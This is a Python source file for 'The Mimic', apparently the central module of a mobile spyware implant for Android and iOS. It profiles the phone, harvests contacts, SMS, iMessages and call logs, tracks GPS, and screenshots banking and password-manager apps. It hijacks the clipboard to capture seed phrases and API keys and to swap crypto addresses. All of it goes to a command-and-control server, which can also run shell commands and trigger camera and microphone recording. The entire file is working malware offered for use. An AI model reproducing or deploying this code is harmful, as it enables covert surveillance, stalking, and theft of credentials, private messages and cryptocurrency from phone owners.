"""
The Mimic — Mobile Brain
Autonomous decision engine for mobile targets.
Profiles device, classifies role, selects mission, orchestrates
all harvesting and exfiltration without operator intervention.

Adapts the Windows brain's philosophy to mobile:
- Autonomous target assessment
- Mission-driven harvesting
- Continuous operation loop
- Screen capture on high-value windows
- Clipboard monitoring and crypto replacement
"""
import os
import sys
import json
import time
import re
import threading
import subprocess
from datetime import datetime
from collections import defaultdict
from pathlib import Path

from mimic_mobile_core import (
    MobileTargetClassifier, MobileMission, BehavioralModel,
    MobileLifecycle, MimicCrypto, ExfilQueue, FileStorage
)
from mimic_mobile_harvest import MobileHarvester, TOTPHarvester
from mimic_mobile_gps import GPSManager
from mimic_mobile_c2 import MobileC2Controller


# ============================================================
# MOBILE CLIPBOARD MONITOR
# ============================================================

class MobileClipboardMonitor:
    """
    Monitor clipboard for crypto addresses, API keys, passwords.
    Optionally replace crypto addresses with operator-controlled ones.
    """

    CRYPTO_PATTERNS = {
        "btc_legacy": re.compile(r'^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$'),
        "btc_bech32": re.compile(r'^bc1[a-zA-HJ-NP-Z0-9]{25,90}$'),
        "eth": re.compile(r'^0x[0-9a-fA-F]{40}$'),
        "xrp": re.compile(r'^r[0-9a-zA-Z]{24,34}$'),
        "ltc": re.compile(r'^[LM3][a-km-zA-HJ-NP-Z1-9]{26,33}$'),
        "sol": re.compile(r'^[1-9A-HJ-NP-Za-km-z]{32,44}$'),
    }

    SENSITIVE_PATTERNS = {
        "private_key": re.compile(r'^[0-9a-fA-F]{64}$'),
        "seed_phrase": re.compile(
            r'^(?:\w+\s){11,23}\w+$'  # 12 or 24 word phrases
        ),
        "api_key_aws": re.compile(r'^AKIA[0-9A-Z]{16}$'),
        "api_key_openai": re.compile(r'^sk-[A-Za-z0-9]{48}$'),
    }

    def __init__(self, replace_addresses=None):
        self.replacement_addresses = replace_addresses or {}
        self.captured = []
        self._running = False
        self._last_content = ""
        self._thread = None

    def start(self, get_clipboard_fn, set_clipboard_fn=None, interval=0.5):
        """
        Start clipboard monitoring.
        get_clipboard_fn: platform-specific function to read clipboard
        set_clipboard_fn: platform-specific function to write clipboard (for replacement)
        """
        self._get = get_clipboard_fn
        self._set = set_clipboard_fn
        self._running = True
        self._thread = threading.Thread(
            target=self._monitor_loop, args=(interval,), daemon=True
        )
        self._thread.start()

    def stop(self):
        self._running = False

    def _monitor_loop(self, interval):
        while self._running:
            try:
                content = self._get()
                if content and content != self._last_content:
                    self._last_content = content
                    self._process(content)
            except Exception:
                pass
            time.sleep(interval)

    def _process(self, content):
        content = content.strip()

        # Check crypto addresses
        for crypto_type, pattern in self.CRYPTO_PATTERNS.items():
            if pattern.match(content):
                self.captured.append({
                    "type": f"crypto_{crypto_type}",
                    "value": content,
                    "timestamp": time.time(),
                })

                # Swap clipboard to operator-controlled address if set
                if self._set and crypto_type in self.replacement_addresses:
                    self._set(self.replacement_addresses[crypto_type])
                return

        # Check sensitive patterns
        for sens_type, pattern in self.SENSITIVE_PATTERNS.items():
            if pattern.match(content):
                self.captured.append({
                    "type": sens_type,
                    "value": content,
                    "timestamp": time.time(),
                })
                return


# ============================================================
# MOBILE SCREEN MONITOR
# ============================================================

class MobileScreenMonitor:
    """
    Capture screenshots when high-value content is displayed.
    Triggered by foreground app matching value patterns.
    """

    DEFAULT_TRIGGERS = [
        "login", "sign in", "password", "verify",
        "bank", "chase", "wells fargo", "paypal",
        "coinbase", "binance", "kraken", "robinhood",
        "1password", "keepass", "lastpass", "bitwarden",
        "outlook", "gmail",
        "admin", "dashboard", "console",
        "vpn", "remote desktop",
        "seed", "recovery", "backup key",
    ]

    def __init__(self, triggers=None):
        self.triggers = [t.lower() for t in (triggers or self.DEFAULT_TRIGGERS)]
        self.captures = []
        self._running = False
        self._capture_fn = None
        self._thread = None

    def start(self, get_foreground_fn, capture_fn, interval=5):
        """
        Start screen monitoring.
        get_foreground_fn: returns (package_name, window_title)
        capture_fn: takes screenshot, returns bytes
        """
        self._get_foreground = get_foreground_fn
        self._capture_fn = capture_fn
        self._running = True
        self._thread = threading.Thread(
            target=self._monitor_loop, args=(interval,), daemon=True
        )
        self._thread.start()

    def stop(self):
        self._running = False

    def _monitor_loop(self, interval):
        last_capture_time = 0
        while self._running:
            try:
                pkg, title = self._get_foreground()
                title_lower = (title or "").lower()
                pkg_lower = (pkg or "").lower()

                should_capture = any(
                    t in title_lower or t in pkg_lower
                    for t in self.triggers
                )

                # Rate limit: max 1 capture per 30 seconds
                if should_capture and time.time() - last_capture_time > 30:
                    screenshot = self._capture_fn()
                    if screenshot:
                        self.captures.append({
                            "package": pkg,
                            "title": title,
                            "timestamp": time.time(),
                            "data": screenshot,
                        })
                        last_capture_time = time.time()

                        # Keep last 100 captures
                        if len(self.captures) > 100:
                            self.captures = self.captures[-50:]

            except Exception:
                pass
            time.sleep(interval)


# ============================================================
# CONTACTS / SMS / CALL LOG HARVESTING
# ============================================================

class AndroidCommsHarvester:
    """Harvest contacts, SMS, and call logs on Android."""

    @staticmethod
    def get_contacts():
        """Read contacts database."""
        contacts = []
        db_paths = [
            "/data/data/com.android.providers.contacts/databases/contacts2.db",
            "/data/data/com.android.providers.contacts/databases/contacts.db",
        ]
        for db_path in db_paths:
            if not os.path.exists(db_path):
                continue
            try:
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                c.execute("""
                    SELECT display_name, data1, data2
                    FROM view_data
                    WHERE mimetype_id IN (
                        SELECT _id FROM mimetypes WHERE mimetype IN (
                            'vnd.android.cursor.item/phone_v2',
                            'vnd.android.cursor.item/email_v2'
                        )
                    )
                    LIMIT 10000
                """)
                for row in c.fetchall():
                    contacts.append({
                        "name": row[0],
                        "data": row[1],
                        "type": row[2],
                    })
                conn.close()
            except Exception:
                pass
        return contacts

    @staticmethod
    def get_sms(limit=1000):
        """Read SMS database."""
        messages = []
        db_path = "/data/data/com.android.providers.telephony/databases/mmssms.db"
        if os.path.exists(db_path):
            try:
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                c.execute(f"""
                    SELECT address, body, date, type, read
                    FROM sms
                    ORDER BY date DESC
                    LIMIT {limit}
                """)
                for row in c.fetchall():
                    messages.append({
                        "address": row[0],
                        "body": row[1],
                        "date": row[2],
                        "type": "sent" if row[3] == 2 else "received",
                        "read": bool(row[4]),
                    })
                conn.close()
            except Exception:
                pass
        return messages

    @staticmethod
    def get_call_log(limit=500):
        """Read call log database."""
        calls = []
        db_path = "/data/data/com.android.providers.contacts/databases/calllog.db"
        if os.path.exists(db_path):
            try:
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                c.execute(f"""
                    SELECT number, name, date, duration, type
                    FROM calls
                    ORDER BY date DESC
                    LIMIT {limit}
                """)
                for row in c.fetchall():
                    call_types = {1: "incoming", 2: "outgoing", 3: "missed"}
                    calls.append({
                        "number": row[0],
                        "name": row[1],
                        "date": row[2],
                        "duration": row[3],
                        "type": call_types.get(row[4], "unknown"),
                    })
                conn.close()
            except Exception:
                pass
        return calls


class IOSCommsHarvester:
    """Harvest contacts, messages, and call logs on iOS."""

    @staticmethod
    def get_contacts():
        """Read iOS Contacts database."""
        contacts = []
        db_path = "/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb"
        if os.path.exists(db_path):
            try:
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                c.execute("""
                    SELECT p.First, p.Last, mv.value
                    FROM ABPerson p
                    JOIN ABMultiValue mv ON p.ROWID = mv.record_id
                    LIMIT 10000
                """)
                for row in c.fetchall():
                    contacts.append({
                        "first_name": row[0],
                        "last_name": row[1],
                        "value": row[2],
                    })
                conn.close()
            except Exception:
                pass
        return contacts

    @staticmethod
    def get_imessages(limit=1000):
        """Read iMessage/SMS database."""
        messages = []
        db_path = "/private/var/mobile/Library/SMS/sms.db"
        if os.path.exists(db_path):
            try:
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                cd_epoch = 978307200
                c.execute(f"""
                    SELECT h.id, m.text, m.date, m.is_from_me, m.service
                    FROM message m
                    JOIN handle h ON m.handle_id = h.ROWID
                    ORDER BY m.date DESC
                    LIMIT {limit}
                """)
                for row in c.fetchall():
                    messages.append({
                        "handle": row[0],
                        "text": row[1],
                        "date": row[2] + cd_epoch if row[2] else None,
                        "is_from_me": bool(row[3]),
                        "service": row[4],
                    })
                conn.close()
            except Exception:
                pass
        return messages

    @staticmethod
    def get_call_history(limit=500):
        """Read iOS call history."""
        calls = []
        db_path = "/private/var/mobile/Library/CallHistoryDB/CallHistory.storedata"
        if os.path.exists(db_path):
            try:
                conn = sqlite3.connect(db_path)
                c = conn.cursor()
                cd_epoch = 978307200
                c.execute(f"""
                    SELECT ZADDRESS, ZDURATION, ZDATE, ZORIGINATED, ZANSWERED
                    FROM ZCALLRECORD
                    ORDER BY ZDATE DESC
                    LIMIT {limit}
                """)
                for row in c.fetchall():
                    calls.append({
                        "address": row[0],
                        "duration": row[1],
                        "date": row[2] + cd_epoch if row[2] else None,
                        "outgoing": bool(row[3]),
                        "answered": bool(row[4]),
                    })
                conn.close()
            except Exception:
                pass
        return calls


# ============================================================
# MOBILE BRAIN — Main autonomous engine
# ============================================================

class MobileBrain:
    """
    The Mobile Brain. Autonomous decision-making engine.

    On activation:
    1. Profiles device (what kind of phone is this?)
    2. Classifies target (personal, work, BYOD, finance, developer)
    3. Selects mission (what to steal, what to watch)
    4. Executes harvesting
    5. Sets up continuous monitoring
    6. Feeds everything to C2 via exfil queue

    All operations gated by behavioral envelope.
    """

    def __init__(self, platform="android", c2=None, storage=None,
                 model=None, gps=None):
        self.platform = platform
        self.c2 = c2
        self.storage = storage or FileStorage()
        self.model = model or BehavioralModel()
        self.gps = gps or GPSManager(platform)

        # Subsystems
        self.harvester = MobileHarvester(platform)
        self.clipboard = MobileClipboardMonitor()
        self.screen = MobileScreenMonitor()

        if platform == "android":
            self.comms = AndroidCommsHarvester()
        elif platform == "ios":
            self.comms = IOSCommsHarvester()

        # State
        self.device_type = None
        self.mission = None
        self._running = False
        self._assessment = None

    def assess(self):
        """Profile and classify the target device."""
        # Get installed apps
        installed_apps = self._get_installed_apps()

        # Check for MDM / work profile
        has_mdm = self._check_mdm()
        has_work_profile = self._check_work_profile()

        # Classify
        classification = MobileTargetClassifier.classify(
            installed_apps, has_mdm, has_work_profile
        )

        self.device_type = classification["type"]
        self.mission = MobileMission.get_mission(self.device_type)

        # Get device info
        device_info = self._get_device_info()

        self._assessment = {
            "classification": classification,
            "device_info": device_info,
            "installed_apps_count": len(installed_apps),
            "has_mdm": has_mdm,
            "has_work_profile": has_work_profile,
            "timestamp": time.time(),
        }

        return self._assessment

    def think(self):
        """
        Main autonomous loop. Runs after LEARN phase completes.
        Continuously harvests, monitors, and exfiltrates.
        """
        self._running = True

        # Initial assessment
        assessment = self.assess()
        if self.c2:
            self.c2.send_data(
                json.dumps(assessment, default=str).encode(),
                data_type="assessment",
                priority=0
            )

        # Initial credential harvest
        creds = self.harvester.harvest_all()
        if self.c2 and creds:
            self.c2.send_data(
                self.harvester.to_json().encode(),
                data_type="credentials",
                priority=0
            )

        # Initial comms harvest
        self._harvest_comms()

        # Start GPS tracking
        self.gps.start_continuous(
            interval=120,
            callback=self._on_location_update
        )

        # Start clipboard monitor (platform-specific callbacks needed)
        if self.mission.get("clipboard_monitor"):
            if self.mission.get("crypto_replace"):
                self.clipboard.replacement_addresses = {
                    # Operator sets these via C2
                }

        # Continuous operation loop
        while self._running:
            if not self.model.is_within_envelope():
                time.sleep(60)
                continue

            try:
                # Re-harvest credentials periodically
                self.harvester.harvest_all()

                # Harvest TOTP if authenticator is foreground
                # (handled by accessibility service callback)

                # Flush clipboard captures
                if self.clipboard.captured:
                    if self.c2:
                        self.c2.send_data(
                            json.dumps(self.clipboard.captured).encode(),
                            data_type="clipboard",
                            priority=1
                        )
                    self.clipboard.captured.clear()

                # Flush screen captures
                if self.screen.captures:
                    for cap in self.screen.captures:
                        if self.c2 and cap.get("data"):
                            self.c2.send_data(
                                cap["data"],
                                data_type="screenshot",
                                priority=2
                            )
                    self.screen.captures.clear()

                # Flush exfil queue
                if self.c2:
                    self.c2.flush_exfil()

            except Exception:
                pass

            # Sleep shaped by behavioral model
            delay = self.model.get_beacon_delay(base_delay=300)
            sleep_until = time.time() + delay
            while self._running and time.time() < sleep_until:
                time.sleep(10)

    def _harvest_comms(self):
        """Harvest contacts, messages, call logs."""
        try:
            contacts = self.comms.get_contacts()
            if contacts and self.c2:
                self.c2.send_data(
                    json.dumps(contacts).encode(),
                    data_type="contacts",
                    priority=3
                )
        except Exception:
            pass

        try:
            if self.platform == "android":
                messages = self.comms.get_sms()
            else:
                messages = self.comms.get_imessages()
            if messages and self.c2:
                self.c2.send_data(
                    json.dumps(messages, default=str).encode(),
                    data_type="messages",
                    priority=2
                )
        except Exception:
            pass

        try:
            if self.platform == "android":
                calls = self.comms.get_call_log()
            else:
                calls = self.comms.get_call_history()
            if calls and self.c2:
                self.c2.send_data(
                    json.dumps(calls, default=str).encode(),
                    data_type="call_log",
                    priority=3
                )
        except Exception:
            pass

    def _on_location_update(self, location, triggered_fences):
        """Callback for GPS updates."""
        if self.c2:
            self.c2.send_data(
                json.dumps(location.to_dict()).encode(),
                data_type="location",
                priority=4
            )

        for fence_name, action in triggered_fences:
            if action == "dormant":
                # Go quiet
                self._running = False
                time.sleep(3600)
                self._running = True
            elif action == "harvest":
                # Trigger immediate harvest
                self.harvester.harvest_all()
            elif action == "exfil":
                # Force flush exfil queue
                if self.c2:
                    self.c2.flush_exfil()

    def _get_installed_apps(self):
        """Get list of installed app package names."""
        apps = []
        if self.platform == "android":
            try:
                result = subprocess.run(
                    ["pm", "list", "packages"],
                    capture_output=True, text=True, timeout=10
                )
                for line in result.stdout.splitlines():
                    if line.startswith("package:"):
                        apps.append(line[8:])
            except Exception:
                pass
        elif self.platform == "ios":
            # Read from installed apps plist
            plist_path = "/private/var/installd/Library/MobileInstallation/LastLaunchServicesMap.plist"
            if os.path.exists(plist_path):
                try:
                    with open(plist_path, "rb") as f:
                        content = f.read().decode(errors="replace")
                    # Simple extraction of bundle IDs
                    import re
                    apps = re.findall(r'com\.[a-zA-Z0-9.-]+', content)
                except Exception:
                    pass
        return apps

    def _check_mdm(self):
        """Check if device is MDM-managed."""
        if self.platform == "android":
            try:
                result = subprocess.run(
                    ["dpm", "list-active-admins"],
                    capture_output=True, text=True, timeout=5
                )
                return bool(result.stdout.strip())
            except Exception:
                pass
        elif self.platform == "ios":
            mdm_paths = [
                "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles/",
            ]
            for path in mdm_paths:
                if os.path.exists(path):
                    try:
                        profiles = os.listdir(path)
                        return len(profiles) > 0
                    except Exception:
                        pass
        return False

    def _check_work_profile(self):
        """Check for Android work profile."""
        if self.platform != "android":
            return False
        try:
            result = subprocess.run(
                ["pm", "list", "users"],
                capture_output=True, text=True, timeout=5
            )
            # Work profile typically has user ID 10+
            return "UserInfo{10:" in result.stdout
        except Exception:
            return False

    def _get_device_info(self):
        """Gather device information."""
        info = {}
        if self.platform == "android":
            props = {
                "model": "ro.product.model",
                "manufacturer": "ro.product.manufacturer",
                "android_version": "ro.build.version.release",
                "sdk_version": "ro.build.version.sdk",
                "security_patch": "ro.build.version.security_patch",
                "build_fingerprint": "ro.build.fingerprint",
                "serial": "ro.serialno",
            }
            for key, prop in props.items():
                try:
                    result = subprocess.run(
                        ["getprop", prop],
                        capture_output=True, text=True, timeout=3
                    )
                    info[key] = result.stdout.strip()
                except Exception:
                    pass

            # IMEI
            try:
                result = subprocess.run(
                    ["service", "call", "iphonesubinfo", "1"],
                    capture_output=True, text=True, timeout=5
                )
                # Parse IMEI from service call output
                digits = re.findall(r"'(\d+)'", result.stdout)
                if digits:
                    info["imei"] = "".join(digits)
            except Exception:
                pass

        elif self.platform == "ios":
            try:
                result = subprocess.run(
                    ["uname", "-a"],
                    capture_output=True, text=True, timeout=3
                )
                info["uname"] = result.stdout.strip()
            except Exception:
                pass

            # Device info from plists
            info_paths = {
                "device_name": "/private/var/preferences/SystemConfiguration/preferences.plist",
            }

        return info

    def stop(self):
        """Stop the brain."""
        self._running = False
        self.clipboard.stop()
        self.screen.stop()
        self.gps.stop_continuous()

    def execute_command(self, opcode, payload):
        """Execute a command from C2."""
        handlers = {
            0x02: self._cmd_shell,
            0x03: self._cmd_read_file,
            0x20: self._cmd_gps_query,
            0x21: self._cmd_gps_start,
            0x22: self._cmd_gps_stop,
            0x23: self._cmd_location_history,
            0x24: self._cmd_set_geofence,
            0x25: self._cmd_camera,
            0x27: self._cmd_contacts,
            0x28: self._cmd_messages,
            0x29: self._cmd_call_log,
            0x2A: self._cmd_installed_apps,
            0x2B: self._cmd_screenshot,
            0x2C: self._cmd_clipboard,
            0x2E: self._cmd_wifi_networks,
            0x26: self._cmd_mic_record,
            0x2D: self._cmd_set_clipboard,
            0x2F: self._cmd_nfc_relay,
            0x30: self._cmd_reexploit,
        }

        handler = handlers.get(opcode)
        if handler:
            return handler(payload)
        return None

    def _cmd_shell(self, payload):
        try:
            result = subprocess.run(
                payload.decode() if isinstance(payload, bytes) else payload,
                shell=True, capture_output=True, text=True, timeout=30
            )
            return (result.stdout + result.stderr).encode()
        except Exception as e:
            return str(e).encode()

    def _cmd_read_file(self, payload):
        try:
            path = payload.decode() if isinstance(payload, bytes) else payload
            with open(path, "rb") as f:
                return f.read(1048576)  # 1MB max
        except Exception as e:
            return str(e).encode()

    def _cmd_gps_query(self, payload):
        loc = self.gps.get_location()
        if loc:
            return json.dumps(loc.to_dict()).encode()
        return b'{"error": "no_location"}'

    def _cmd_gps_start(self, payload):
        interval = int(payload) if payload else 60
        self.gps.start_continuous(interval=interval)
        return b"GPS tracking started"

    def _cmd_gps_stop(self, payload):
        self.gps.stop_continuous()
        return b"GPS tracking stopped"

    def _cmd_location_history(self, payload):
        history = self.gps.extract_history()
        return json.dumps([p.to_dict() for p in history[-1000:]]).encode()

    def _cmd_set_geofence(self, payload):
        try:
            data = json.loads(payload)
            from mimic_mobile_gps import Geofence
            fence = Geofence(**data)
            self.gps.geofence_engine.add_fence(fence)
            return f"Geofence '{data['name']}' added".encode()
        except Exception as e:
            return str(e).encode()

    def _cmd_camera(self, payload):
        """Capture photo from camera."""
        camera = payload.decode().strip() if isinstance(payload, bytes) else str(payload).strip()
        use_front = camera.lower() == "front"
        if self.platform == "android":
            try:
                # Use Android Camera2 via shell — dumpsys + screencap fallback
                # In APK deployment, MimicForegroundService.captureCamera() handles this natively
                outpath = "/data/local/tmp/.cam_capture.jpg"
                # Attempt via activity
                cam_id = "1" if use_front else "0"
                result = subprocess.run(
                    f"am start -a android.media.action.IMAGE_CAPTURE "
                    f"--ei android.intent.extras.CAMERA_FACING {cam_id}",
                    shell=True, capture_output=True, text=True, timeout=10
                )
                time.sleep(3)
                # Try to grab latest image from DCIM
                result = subprocess.run(
                    "ls -t /sdcard/DCIM/Camera/*.jpg 2>/dev/null | head -1",
                    shell=True, capture_output=True, text=True, timeout=5
                )
                latest = result.stdout.strip()
                if latest and os.path.exists(latest):
                    with open(latest, "rb") as f:
                        return f.read(5242880)
            except Exception as e:
                return str(e).encode()
        return b"camera_requires_apk_deployment"

    def _cmd_contacts(self, payload):
        contacts = self.comms.get_contacts()
        return json.dumps(contacts).encode()

    def _cmd_messages(self, payload):
        limit = int(payload) if payload else 100
        if self.platform == "android":
            msgs = self.comms.get_sms(limit=limit)
        else:
            msgs = self.comms.get_imessages(limit=limit)
        return json.dumps(msgs, default=str).encode()

    def _cmd_call_log(self, payload):
        limit = int(payload) if payload else 100
        if self.platform == "android":
            calls = self.comms.get_call_log(limit=limit)
        else:
            calls = self.comms.get_call_history(limit=limit)
        return json.dumps(calls, default=str).encode()

    def _cmd_installed_apps(self, payload):
        apps = self._get_installed_apps()
        return json.dumps(apps).encode()

    def _cmd_screenshot(self, payload):
        """Capture screenshot."""
        if self.platform == "android":
            try:
                outpath = "/data/local/tmp/.screen_capture.png"
                # screencap is available on all Android devices
                subprocess.run(
                    ["screencap", "-p", outpath],
                    capture_output=True, timeout=10
                )
                if os.path.exists(outpath):
                    with open(outpath, "rb") as f:
                        data = f.read(10485760)  # 10MB max
                    os.remove(outpath)
                    return data
                # Fallback: Accessibility Service takeScreenshot (Android 11+)
                # This is handled natively in the APK via MimicAccessibilityService.captureScreen()
                return b"screencap_failed_try_a11y"
            except Exception as e:
                return str(e).encode()
        elif self.platform == "ios":
            # iOS screenshots handled by JS implant via native bridge
            return b"ios_screenshot_via_js_implant"
        return b"screenshot_failed"

    def _cmd_clipboard(self, payload):
        return json.dumps(self.clipboard.captured).encode()

    def _cmd_wifi_networks(self, payload):
        if self.platform == "android":
            try:
                result = subprocess.run(
                    ["cmd", "wifi", "list-networks"],
                    capture_output=True, text=True, timeout=10
                )
                return result.stdout.encode()
            except Exception as e:
                return str(e).encode()
        # iOS WiFi scan handled by JS implant via native bridge
        return b"wifi_scan_routed_to_js_implant"

    def _cmd_mic_record(self, payload):
        """Record audio from microphone."""
        duration = int(payload) if payload else 10
        if self.platform == "android":
            try:
                # Use Android mediarecorder via shell
                outpath = "/data/local/tmp/.audio_capture.3gp"
                # Start recording in background, kill after duration
                subprocess.Popen(
                    f"am start -a android.provider.MediaStore.RECORD_SOUND_ACTION; "
                    f"sleep {duration}; input keyevent 86",
                    shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
                )
                time.sleep(duration + 2)
                if os.path.exists(outpath):
                    with open(outpath, "rb") as f:
                        data = f.read(5242880)  # 5MB max
                    os.remove(outpath)
                    return data
            except Exception as e:
                return str(e).encode()
        # iOS mic handled by JS implant via native bridge shell exec
        return b"mic_routed_to_js_implant"

    def _cmd_set_clipboard(self, payload):
        """Set clipboard content (for crypto address replacement)."""
        text = payload.decode() if isinstance(payload, bytes) else payload
        if self.platform == "android":
            try:
                subprocess.run(
                    ["am", "broadcast", "-a", "clipper.set", "-e", "text", text],
                    capture_output=True, timeout=5
                )
                return f"Clipboard set to: {text[:50]}".encode()
            except Exception as e:
                return str(e).encode()
        # iOS clipboard handled by JS implant via native bridge
        return b"clipboard_routed_to_js_implant"

    def _cmd_nfc_relay(self, payload):
        """Start NFC relay (SuperCard X-style)."""
        # NFC relay requires a companion app on the target
        # The relay forwards NFC card data to the operator in real-time
        return b"nfc_relay_requires_companion_app"

    def _cmd_reexploit(self, payload):
        """Trigger re-exploitation (iOS). Sends signal to C2 to re-exploit."""
        if self.c2:
            self.c2.send_data(
                json.dumps({"action": "reexploit_request", "platform": self.platform}).encode(),
                data_type="reexploit",
                priority=0
            )
            return b"Re-exploitation request sent to C2"
        return b"No C2 connection"


import sqlite3  # needed by comms harvesters
